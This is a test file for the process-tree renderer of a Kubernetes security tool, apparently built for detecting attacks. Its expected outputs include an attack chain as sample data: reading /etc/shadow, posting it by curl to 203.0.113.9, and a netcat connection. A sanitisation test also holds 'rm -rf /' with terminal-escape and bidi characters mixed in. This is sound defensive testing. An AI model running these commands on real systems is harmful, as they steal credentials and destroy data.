// The terminal tree format of section 9, from real fixtures through the real buildTree.
// ASCII-only source: drawing characters come from the module's constants.
import { describe, expect, it } from 'vitest';
import { buildTree, type TreeNode } from '@kubeshield/correlation';
import { fixtureTreeInputs, loadFixture, type FixtureFile } from '@kubeshield/correlation/testing';
import { ARROW as A, ELBOW as L, PIPE as P, TEE as T, renderTree, type RenderNode, type RuleRef } from './tree-render.js';

const rulesOf = (f: FixtureFile) => new Map<string, RuleRef>(f.detections.map((d) => [d.detection_id, { ruleId: d.rule_id, stage: d.stage }]));
const toRender = (n: TreeNode): RenderNode => ({ ...n, detectionIds: n.detectionIds });
function render(name: string, podUid?: string): string[] {
  const f = loadFixture(name);
  return renderTree(buildTree(fixtureTreeInputs(f, podUid)).nodes.map(toRender), rulesOf(f));
}

const node = (over: Partial<RenderNode> & Pick<RenderNode, 'nodeId' | 'pid'>): RenderNode => ({
  containerId: 'c1',
  generation: 0,
  parentNodeId: null,
  parentPid: null,
  parentMissing: false,
  stub: false,
  name: 'p',
  cmdline: null,
  firstSeenMs: 0,
  detectionIds: [],
  ...over,
});

describe('renderTree', () => {
  it('kill-chain: the section 9 shape, children by first_seen, stub in brackets, real rule ids after the arrow', () => {
    expect(render('kill-chain')).toEqual([
      '[sh] pid 1 (inferred)',
      `${L}bash  pid 214  ${A} KS-RT-001 (execution)`,
      `   ${T}kubectl get pods -n payments  pid 217  ${A} KS-RT-012 (discovery)`,
      `   ${T}kubectl auth can-i --list  pid 218  ${A} KS-RT-012 (discovery)`,
      `   ${T}cat /etc/shadow  pid 220  ${A} KS-RT-004 (credential access)`,
      `   ${T}curl -s -X POST --data-binary @/etc/shadow http://203.0.113.9/x  pid 221  ${A} KS-RT-002 (command and control), KS-RT-006 (command and control)`,
      `   ${L}nc 203.0.113.9 4444  pid 222  ${A} KS-RT-002 (command and control), KS-RT-006 (command and control), KS-RT-007 (command and control)`,
    ]);
  });

  it('pid-reuse: the second process on the same pid is drawn as a new generation', () => {
    const lines = render('pid-reuse');
    expect(lines.some((l) => l.includes('pid 4242') && !l.includes('generation'))).toBe(true);
    expect(lines.some((l) => l.includes('pid 4242 (reused pid, generation 1)'))).toBe(true);
  });

  it('two-pods: each pod renders only its own processes', () => {
    const f = loadFixture('two-pods');
    const [a, b] = f.pods.map((p) => p.pod_uid);
    const ra = render('two-pods', a);
    const rb = render('two-pods', b);
    expect(ra.length).toBeGreaterThan(1);
    expect(rb.length).toBe(ra.length);
  });

  it('nesting: pipes continue under a non-last child; repeated rules are counted', () => {
    const nodes = [
      node({ nodeId: 1, pid: 1, name: 'init', cmdline: 'init' }),
      node({ nodeId: 2, pid: 10, parentNodeId: 1, parentPid: 1, cmdline: 'a', firstSeenMs: 1, detectionIds: ['d1', 'd2'] }),
      node({ nodeId: 3, pid: 11, parentNodeId: 2, parentPid: 10, cmdline: 'a-child', firstSeenMs: 2 }),
      node({ nodeId: 4, pid: 12, parentNodeId: 1, parentPid: 1, cmdline: 'b', firstSeenMs: 3 }),
    ];
    const rules = new Map<string, RuleRef>([
      ['d1', { ruleId: 'KS-RT-002', stage: 'command_and_control' }],
      ['d2', { ruleId: 'KS-RT-002', stage: 'command_and_control' }],
    ]);
    expect(renderTree(nodes, rules)).toEqual([
      'init  pid 1',
      `${T}a  pid 10  ${A} KS-RT-002 x2 (command and control)`,
      `${P}${L}a-child  pid 11`,
      `${L}b  pid 12`,
    ]);
  });

  it('siblings with the same first_seen are ordered by pid; input order does not matter', () => {
    const nodes = [
      node({ nodeId: 1, pid: 1, cmdline: 'root' }),
      node({ nodeId: 2, pid: 30, parentNodeId: 1, cmdline: 'thirty', firstSeenMs: 5 }),
      node({ nodeId: 3, pid: 20, parentNodeId: 1, cmdline: 'twenty', firstSeenMs: 5 }),
    ];
    const out = renderTree(nodes, new Map());
    expect(out).toEqual(['root  pid 1', `${T}twenty  pid 20`, `${L}thirty  pid 30`]);
    expect(renderTree([...nodes].reverse(), new Map())).toEqual(out);
  });

  it('several containers get a heading each; a root with an unseen parent says so', () => {
    const nodes = [
      node({ nodeId: 1, pid: 7, containerId: 'bbbbbbbbbbbb', cmdline: 'worker', parentPid: 3, parentMissing: true }),
      node({ nodeId: 2, pid: 7, containerId: 'aaaaaaaaaaaa', cmdline: 'web' }),
    ];
    expect(renderTree(nodes, new Map())).toEqual([
      'container aaaaaaaaaaaa',
      '  web  pid 7',
      'container bbbbbbbbbbbb',
      '  worker  pid 7 (parent pid 3 not seen)',
    ]);
  });

  it('a parent cut by the node cap does not hide its children: they become top-level', () => {
    const nodes = [node({ nodeId: 5, pid: 50, parentNodeId: 999, parentPid: 40, cmdline: 'orphan' })];
    expect(renderTree(nodes, new Map())).toEqual(['orphan  pid 50']);
  });

  it('a cycle in the rows (which buildTree never writes) still draws every node once and terminates', () => {
    const nodes = [
      node({ nodeId: 1, pid: 1, parentNodeId: 2, cmdline: 'x' }),
      node({ nodeId: 2, pid: 2, parentNodeId: 1, cmdline: 'y', firstSeenMs: 1 }),
    ];
    expect(renderTree(nodes, new Map())).toEqual(['x  pid 1', `${L}y  pid 2`]);
  });

  it('is iterative: a 20000-deep chain renders without overflowing the stack', () => {
    const nodes = Array.from({ length: 20_000 }, (_, i) => node({ nodeId: i + 1, pid: i + 1, parentNodeId: i === 0 ? null : i, cmdline: `p${i}`, firstSeenMs: i }));
    const out = renderTree(nodes, new Map());
    expect(out).toHaveLength(20_000);
    expect(out[19_999]!.endsWith('p19999  pid 20000')).toBe(true);
  });

  it('hostile command lines: escape sequences, control, bidi and zero-width characters are removed; long ones are cut', () => {
    const esc = String.fromCharCode(0x1b);
    const bidi = String.fromCharCode(0x202e);
    const zw = String.fromCharCode(0x200b);
    const hostile = `curl ${esc}[2J${esc}]0;owned${String.fromCharCode(7)}evil${bidi}txt.exe${zw}\nrm -rf /`;
    const [line] = renderTree([node({ nodeId: 1, pid: 9, cmdline: hostile })], new Map());
    expect(line).toBe('curl eviltxt.exe rm -rf /  pid 9');
    const [long] = renderTree([node({ nodeId: 1, pid: 9, cmdline: 'x'.repeat(5000) })], new Map());
    expect(long!.length).toBeLessThan(140);
    for (const l of [line!, long!]) expect(/[\x00-\x1f\x7f]/.test(l)).toBe(false);
  });

  it('stubs show "?" when the parent name is unknown', () => {
    expect(renderTree([node({ nodeId: 1, pid: 3, stub: true, name: null })], new Map())).toEqual(['[?] pid 3 (inferred)']);
  });
});
